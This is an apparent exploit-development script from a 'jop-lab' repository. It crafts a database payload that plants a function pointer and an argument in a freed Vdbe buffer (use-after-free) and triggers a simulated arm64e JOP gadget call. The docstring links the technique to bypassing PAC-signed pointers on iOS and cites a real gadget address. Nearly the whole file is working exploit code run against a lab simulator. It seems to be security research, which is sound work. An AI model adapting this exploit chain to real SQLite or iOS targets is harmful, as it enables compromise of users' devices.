#!/usr/bin/env python3
"""exp_call.py - jop-lab: demonstrate the gadget call once a freed buffer has
attacker content at +0x18/+0x20.

The payload aOp block itself is freed at NBJOP_FREE n=2 (right after the blob
Vdbe's cursor block at n=1). Its bytes 0..900 are our payload, so bytes
24..31 (slot 0 "nExec" field) and 32..39 (slot 0 "nCycle" field) are chosen
by us: set them to &nb_jop_target (lab address of the target function, the
stand-in for a copied PAC-signed pointer on iOS) and to a marker x0.
With NB_JOP_CALL=1 the lab hook then performs exactly what the arm64e gadget
0x19e913078 does: fn = [p+0x18], x0 = [p+0x20], call fn(x0).

usage: exp_call.py [--tag jc1]
"""
import argparse, os, re, struct, subprocess, sys

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.abspath(os.path.join(HERE, '..', '..'))
sys.path.insert(0, os.path.join(REPO, 'agents', 'arb-write'))
import gen_pw, mkprog, gen_dyn_fce5  # noqa: E402

WORK = os.environ.get('WORK', '/tmp/jop-lab')
SIM = os.path.join(WORK, 'sim_jop')


def sim_target_addr():
    """address of nb_jop_target in sim_jop (fixed, -no-pie) via nm"""
    out = subprocess.run(['nm', SIM], capture_output=True, text=True).stdout
    for l in out.splitlines():
        p = l.split()
        if len(p) == 3 and p[2] == 'nb_jop_target':
            return int(p[0], 16)
    raise SystemExit('nb_jop_target not found in nm output')


def run(tag='jc1', marker=0x1234ABCD, x0=0x1122334455667788):
    tgt = sim_target_addr()
    pay = bytearray(gen_dyn_fce5.placeholder_payload(301, 'write'))
    struct.pack_into('<Q', pay, 24, tgt)     # slot 0 bytes 24..31 -> [p+0x18]
    struct.pack_into('<Q', pay, 32, x0)      # slot 0 bytes 32..39 -> [p+0x20]
    pay = bytes(pay)
    ok, est, out = mkprog.check_framing(pay)
    print('target=%#x x0=%#x framing ok=%s' % (tgt, x0, ok))
    src = os.path.join(WORK, 'src_%s.db' % tag)
    db = os.path.join(WORK, '%s.db' % tag)
    outdb = os.path.join(WORK, 'o%s.db' % tag)
    gen_pw.build(src, pay, 42, 1016, None)
    gen_dyn_fce5.build(src, db, mode='dyn', nrow=2, target=0x40, marker=marker, kind='write')
    env = dict(os.environ, NB_JOP_ARM='1', NB_JOP_CALL='1', NB_JOP_TRACE='1', NB_JOP_MAX='4',
               NB_SETCOOKIE='1', NB_FTSTAB='1')
    p = subprocess.run([SIM, 'run', db, outdb], capture_output=True, text=True, env=env, timeout=120)
    open(os.path.join(WORK, '%s.err' % tag), 'w').write(p.stderr)
    open(os.path.join(WORK, '%s.out' % tag), 'w').write(p.stdout)
    print('=== %s exit=%d' % (tag, p.returncode))
    for l in (p.stdout + p.stderr).splitlines():
        if any(k in l for k in ('VACUUM main INTO', 'NBJOP_FREE', 'NBJOP_CALL', 'NBJOP_TARGET',
                                'NBJOP_SUMMARY', 'NBJOP_ARMED', 'NBSEGV ')):
            print(' ', l[:250])
    return p


if __name__ == '__main__':
    ap = argparse.ArgumentParser()
    ap.add_argument('--tag', default='jc1')
    ap.add_argument('--marker', type=lambda x: int(x, 0), default=0x1234ABCD)
    ap.add_argument('--x0', type=lambda x: int(x, 0), default=0x1122334455667788)
    a = ap.parse_args()
    run(a.tag, a.marker, a.x0)
